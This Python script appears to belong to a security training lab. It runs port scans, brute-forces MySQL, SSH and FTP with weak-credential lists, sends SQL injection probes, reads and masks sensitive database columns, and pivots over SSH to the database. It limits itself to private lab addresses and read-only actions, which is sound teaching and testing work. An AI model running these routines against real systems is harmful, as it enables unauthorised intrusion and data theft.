#!/usr/bin/env python3
"""
Real attacks against one InsightX lab environment.

Runs inside the insightx/attacker container, which the orchestrator attaches only to
that environment's private Docker network. Targets come from LAB_TARGETS (JSON list of
{"id", "name", "lab_type", "ip"}); the attack id is argv[1]. The result is one JSON
object on stdout.

Guard rails (on top of the network isolation):
- Only the IPs in LAB_TARGETS are contacted, and only if they are private addresses.
- Read-only: no payload or query modifies data (no DROP/DELETE/UPDATE/INSERT), no
  persistence, nothing is uploaded. Commands run over SSH are a fixed allow-list.
- Small credential lists and short timeouts: this demonstrates weaknesses, it does
  not flood anything.
- Sensitive values read from the lab (passwords, card numbers, SSNs) are masked.
"""

import ipaddress
import json
import os
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any, Callable, Dict, List, Optional, Tuple

TIMEOUT = 3.0
COMMON_PORTS = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 80: "http", 443: "https", 445: "smb",
    3306: "mysql", 3389: "rdp", 5432: "postgresql", 6379: "redis", 8080: "http-alt", 33060: "mysqlx",
}
PLAINTEXT_SERVICES = {"ftp", "telnet", "http", "http-alt"}

MYSQL_CREDENTIALS = [("root", ""), ("root", "root"), ("root", "admin123"), ("admin", "admin123"),
                     ("webapp", "password123"), ("guest", ""), ("test", "test123")]
SSH_CREDENTIALS = [("root", "root"), ("admin", "admin"), ("admin", "admin123"), ("user1", "password123"),
                   ("guest", "")]
FTP_CREDENTIALS = [("anonymous", ""), ("user1", "password123"), ("admin", "admin123")]

# Classic probes; harmless if they land, and the target has no write path behind them anyway.
SQLI_PROBES = ["'", "' OR '1'='1", "1 OR 1=1", "' UNION SELECT NULL--", "admin'--"]
SQL_ERROR_MARKERS = ["sql syntax", "mysql_fetch", "sqlstate", "odbc", "unclosed quotation", "pg_query",
                     "sqlite3", "you have an error in your sql"]

# The only commands ever run on a host reached over SSH.
SSH_RECON = ["id", "hostname", "uname -sr", "ls /home"]


def mask(value: Any) -> str:
    text = "" if value is None else str(value)
    if len(text) <= 4:
        return "*" * len(text)
    return "*" * (len(text) - 4) + text[-4:]


class Attack:
    def __init__(self, attack_id: str, name: str, targets: List[Dict[str, str]]):
        self.allowed = {t["ip"] for t in targets}
        self.targets = targets
        self.result: Dict[str, Any] = {
            "attack_id": attack_id,
            "attack_type": name,
            "simulated": False,
            "success": False,
            "vulnerabilities_exploited": [],
            "systems_compromised": [],
            "data_accessed": [],
            "persistence_achieved": False,
            "lateral_movement": [],
            "attack_timeline": [],
            "findings": [],
            "technical_details": {},
        }

    # -- bookkeeping
    def step(self, action: str, target: str, outcome: str, **detail: Any) -> None:
        self.result["attack_timeline"].append(
            {"timestamp": round(time.time(), 3), "action": action, "target": target, "result": outcome, **detail}
        )

    def finding(self, target: Dict[str, str], title: str, severity: str, evidence: str, vuln: str) -> None:
        self.result["findings"].append(
            {"target": target["name"], "lab_type": target["lab_type"], "title": title, "severity": severity,
             "evidence": evidence}
        )
        if vuln not in self.result["vulnerabilities_exploited"]:
            self.result["vulnerabilities_exploited"].append(vuln)

    def compromised(self, target: Dict[str, str]) -> None:
        if target["name"] not in self.result["systems_compromised"]:
            self.result["systems_compromised"].append(target["name"])
        self.result["success"] = True

    def check(self, ip: str) -> None:
        if ip not in self.allowed or not ipaddress.ip_address(ip).is_private:
            raise PermissionError(f"refusing to contact {ip}: not a target of this lab")

    # -- primitives
    def port_open(self, ip: str, port: int) -> bool:
        self.check(ip)
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(1.0)
            return sock.connect_ex((ip, port)) == 0

    def banner(self, ip: str, port: int) -> str:
        self.check(ip)
        try:
            with socket.create_connection((ip, port), timeout=TIMEOUT) as sock:
                sock.settimeout(TIMEOUT)
                if COMMON_PORTS.get(port, "").startswith("http"):
                    sock.sendall(b"HEAD / HTTP/1.0\r\nHost: lab\r\n\r\n")
                data = sock.recv(256)
            text = "".join(ch for ch in data.decode("latin-1", "replace") if ch.isprintable() or ch == "\n")
            lines = [line.strip() for line in text.splitlines() if len(line.strip()) >= 3]
            return lines[0][:120] if lines else ""
        except OSError:
            return ""

    def http(self, ip: str, port: int, path: str) -> Tuple[int, str, Dict[str, str]]:
        self.check(ip)
        request = urllib.request.Request(f"http://{ip}:{port}{path}", headers={"User-Agent": "insightx-lab"})
        try:
            with urllib.request.urlopen(request, timeout=TIMEOUT) as response:
                return response.status, response.read(4096).decode("utf-8", "replace"), dict(response.headers)
        except urllib.error.HTTPError as err:
            return err.code, err.read(2048).decode("utf-8", "replace"), dict(err.headers or {})
        except OSError:
            return 0, "", {}

    def mysql(self, ip: str, user: str, password: str):
        self.check(ip)
        import pymysql

        return pymysql.connect(host=ip, port=3306, user=user, password=password, connect_timeout=4,
                               read_timeout=6, charset="utf8mb4")

    def ssh(self, ip: str, user: str, password: str):
        self.check(ip)
        import paramiko

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ip, port=22, username=user, password=password, timeout=4, banner_timeout=4,
                       auth_timeout=4, allow_agent=False, look_for_keys=False)
        return client

    def of_type(self, lab_type: str) -> List[Dict[str, str]]:
        return [t for t in self.targets if t["lab_type"] == lab_type]


# ------------------------------------------------------------------ attacks

def port_scan(attack: Attack) -> None:
    services: Dict[str, Dict[str, Any]] = {}
    for target in attack.targets:
        open_ports = {}
        for port, service in COMMON_PORTS.items():
            if attack.port_open(target["ip"], port):
                open_ports[port] = {"service": service, "banner": attack.banner(target["ip"], port)}
        services[target["name"]] = open_ports
        attack.step("tcp_connect_scan", target["name"], "open ports found" if open_ports else "no open ports",
                    open_ports=sorted(open_ports))
        for port, info in open_ports.items():
            if info["service"] in PLAINTEXT_SERVICES:
                attack.finding(target, f"Plaintext {info['service'].upper()} on port {port}", "medium",
                               info["banner"] or f"port {port} open", "plaintext_transmission")
            if info["service"] in ("telnet", "rdp", "ftp"):
                attack.finding(target, f"Remote access service {info['service']} exposed", "high",
                               info["banner"] or f"port {port} open", "exposed_remote_access")
            if info["service"] in ("mysql", "mysqlx", "postgresql", "redis"):
                attack.finding(target, f"Database port {port} reachable from the network", "high",
                               f"port {port} open ({info['service']})", "exposed_database")
            version = info["banner"]
            if version and any(word in version for word in ("OpenSSH", "vsFTPd", "Apache", "nginx", "Werkzeug")):
                attack.finding(target, "Service version disclosed in banner", "low", version, "information_disclosure")
    attack.result["technical_details"]["open_ports"] = services
    attack.result["success"] = any(services.values())


def brute_force(attack: Attack) -> None:
    found: Dict[str, List[str]] = {}
    for target in attack.targets:
        ip = target["ip"]
        if attack.port_open(ip, 3306):
            for user, password in MYSQL_CREDENTIALS:
                try:
                    attack.mysql(ip, user, password).close()
                except Exception:
                    attack.step("mysql_login", target["name"], "failed", user=user)
                    continue
                attack.step("mysql_login", target["name"], "success", user=user)
                found.setdefault(target["name"], []).append(f"mysql:{user}:{mask(password) or '(empty)'}")
                attack.finding(target, f"MySQL login with weak password for '{user}'", "critical",
                               f"{user} / {mask(password) or '(empty password)'}", "weak_credentials")
                attack.compromised(target)
        if attack.port_open(ip, 22):
            for user, password in SSH_CREDENTIALS:
                try:
                    attack.ssh(ip, user, password).close()
                except Exception:
                    attack.step("ssh_login", target["name"], "failed", user=user)
                    continue
                attack.step("ssh_login", target["name"], "success", user=user)
                found.setdefault(target["name"], []).append(f"ssh:{user}:{mask(password) or '(empty)'}")
                attack.finding(target, f"SSH login with weak password for '{user}'", "critical",
                               f"{user} / {mask(password) or '(empty password)'}", "weak_credentials")
                attack.compromised(target)
        if attack.port_open(ip, 21):
            import ftplib

            for user, password in FTP_CREDENTIALS:
                try:
                    attack.check(ip)
                    with ftplib.FTP() as ftp:
                        ftp.connect(ip, 21, timeout=TIMEOUT)
                        ftp.login(user, password)
                        listing = ftp.nlst()[:10]
                except Exception:
                    attack.step("ftp_login", target["name"], "failed", user=user)
                    continue
                attack.step("ftp_login", target["name"], "success", user=user, files=len(listing))
                attack.finding(target, f"FTP login as '{user}'", "high",
                               f"{len(listing)} entries listed", "weak_credentials")
                attack.compromised(target)
        for port in (8080,):
            if target["lab_type"] == "firewall" and attack.port_open(ip, port):
                status, body, _ = attack.http(ip, port, "/status")
                if status == 200:
                    attack.step("firewall_api", target["name"], "unauthenticated access", path="/status")
                    attack.finding(target, "Firewall management API needs no login", "critical",
                                   body[:120], "broken_authentication")
                    attack.compromised(target)
    attack.result["technical_details"]["credentials_found"] = found


def sql_injection(attack: Attack) -> None:
    web_details: Dict[str, Any] = {}
    for target in attack.targets:
        ip = target["ip"]
        for port in (80, 8080):
            if not attack.port_open(ip, port):
                continue
            tested, injectable = 0, []
            for path in ("/", "/index.php", "/search", "/api/users", "/login"):
                for probe in SQLI_PROBES:
                    query = urllib.parse.urlencode({"id": probe, "q": probe})
                    status, body, _ = attack.http(ip, port, f"{path}?{query}")
                    tested += 1
                    if any(marker in body.lower() for marker in SQL_ERROR_MARKERS):
                        injectable.append({"path": path, "probe": probe, "status": status})
            web_details[f"{target['name']}:{port}"] = {"requests": tested, "injectable": injectable}
            if injectable:
                attack.finding(target, "SQL error returned for injected input", "critical",
                               f"{injectable[0]['path']} with {injectable[0]['probe']!r}", "sql_injection")
                attack.compromised(target)
                attack.step("http_sqli", target["name"], "injectable", port=port)
            else:
                attack.step("http_sqli", target["name"], "no injectable parameter found", port=port, requests=tested)
    attack.result["technical_details"]["web_injection"] = web_details

    # The database itself: reachable with weak credentials, sensitive data stored in plain text.
    for target in attack.targets:
        if not attack.port_open(target["ip"], 3306):
            continue
        for user, password in MYSQL_CREDENTIALS:
            try:
                connection = attack.mysql(target["ip"], user, password)
            except Exception:
                continue
            with connection:
                summary = read_database(connection)
            attack.step("database_read", target["name"], "success", user=user, tables=len(summary["tables"]))
            attack.result["technical_details"]["database"] = summary
            attack.result["data_accessed"] = [f"{t['table']} ({t['rows']} rows)" for t in summary["tables"]]
            attack.finding(target, f"Database readable with weak credentials ('{user}')", "critical",
                           ", ".join(attack.result["data_accessed"]) or "no tables", "weak_credentials")
            if summary["plaintext_secrets"]:
                attack.finding(target, "Sensitive data stored in plain text", "critical",
                               "; ".join(summary["plaintext_secrets"]), "sensitive_data_exposure")
            attack.compromised(target)
            break


def read_database(connection) -> Dict[str, Any]:
    """Read-only look at the lab database: tables, row counts, a masked sample of sensitive columns."""
    tables: List[Dict[str, Any]] = []
    secrets: List[str] = []
    with connection.cursor() as cursor:
        cursor.execute(
            "SELECT table_schema, table_name FROM information_schema.tables "
            "WHERE table_schema NOT IN ('mysql','sys','performance_schema','information_schema') LIMIT 30"
        )
        for schema, table in cursor.fetchall():
            cursor.execute(f"SELECT COUNT(*) FROM `{schema}`.`{table}`")
            tables.append({"table": f"{schema}.{table}", "rows": cursor.fetchone()[0]})
            cursor.execute(
                "SELECT column_name FROM information_schema.columns WHERE table_schema=%s AND table_name=%s",
                (schema, table),
            )
            columns = [row[0] for row in cursor.fetchall()]
            sensitive = [c for c in columns if any(k in c.lower() for k in ("password", "credit_card", "ssn", "card"))]
            if sensitive:
                cursor.execute(f"SELECT {', '.join(f'`{c}`' for c in sensitive)} FROM `{schema}`.`{table}` LIMIT 1")
                row = cursor.fetchone()
                if row:
                    secrets.append(f"{schema}.{table}: " + ", ".join(f"{c}={mask(v)}" for c, v in zip(sensitive, row)))
    return {"tables": tables, "plaintext_secrets": secrets}


def lateral_movement(attack: Attack) -> None:
    """Log in to the workstation over SSH, then reach the database from it."""
    databases = attack.of_type("database_server")
    for target in attack.of_type("user_workstation"):
        if not attack.port_open(target["ip"], 22):
            attack.step("ssh_pivot", target["name"], "ssh not reachable")
            continue
        for user, password in SSH_CREDENTIALS:
            try:
                client = attack.ssh(target["ip"], user, password)
            except Exception:
                continue
            with client:
                attack.step("ssh_login", target["name"], "success", user=user)
                attack.compromised(target)
                attack.finding(target, f"Foothold on workstation as '{user}'", "critical",
                               f"SSH {user} / {mask(password) or '(empty password)'}", "weak_credentials")
                recon = {}
                for command in SSH_RECON:
                    _, stdout, _ = client.exec_command(command, timeout=5)
                    recon[command] = stdout.read(400).decode("utf-8", "replace").strip()
                attack.result["technical_details"]["workstation_recon"] = recon
                for db in databases:
                    attack.check(db["ip"])
                    # Fixed, read-only query using the app's credentials found on the network.
                    command = (f"mysql -h {db['ip']} -u webapp -ppassword123 --connect-timeout=4 -N "
                               "-e 'SELECT COUNT(*) FROM ecommerce.users' 2>/dev/null")
                    _, stdout, _ = client.exec_command(command, timeout=10)
                    output = stdout.read(200).decode("utf-8", "replace").strip()
                    if output.isdigit():
                        attack.result["lateral_movement"].append(f"{target['name']} -> {db['name']}")
                        attack.result["data_accessed"].append(f"ecommerce.users ({output} rows) via {target['name']}")
                        attack.step("pivot_to_database", db["name"], "success", via=target["name"])
                        attack.finding(db, "Database reachable from the user workstation", "critical",
                                       f"{output} user records read through {target['name']}", "lateral_movement")
                        attack.compromised(db)
                    else:
                        attack.step("pivot_to_database", db["name"], "failed", via=target["name"])
            return
        attack.step("ssh_pivot", target["name"], "no weak SSH credentials")
    if not attack.of_type("user_workstation"):
        attack.step("ssh_pivot", "-", "no workstation in this lab")


ATTACKS: Dict[str, Tuple[str, Callable[[Attack], None]]] = {
    "port_scan": ("Port Scanning", port_scan),
    "brute_force": ("Credential Brute Force", brute_force),
    "sql_injection": ("SQL Injection & Database Exposure", sql_injection),
    "lateral_movement": ("Lateral Movement", lateral_movement),
}


def main(argv: List[str]) -> int:
    attack_id = argv[1] if len(argv) > 1 else ""
    if attack_id not in ATTACKS:
        print(json.dumps({"error": f"unknown attack {attack_id!r}"}))
        return 2
    targets = json.loads(os.environ.get("LAB_TARGETS", "[]"))
    targets = [t for t in targets if isinstance(t, dict) and t.get("ip")]
    name, run = ATTACKS[attack_id]
    attack = Attack(attack_id, name, targets)
    started = time.time()
    try:
        run(attack)
    except PermissionError as err:
        attack.result["error"] = str(err)
    attack.result["duration_seconds"] = round(time.time() - started, 2)
    print(json.dumps(attack.result, default=str))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
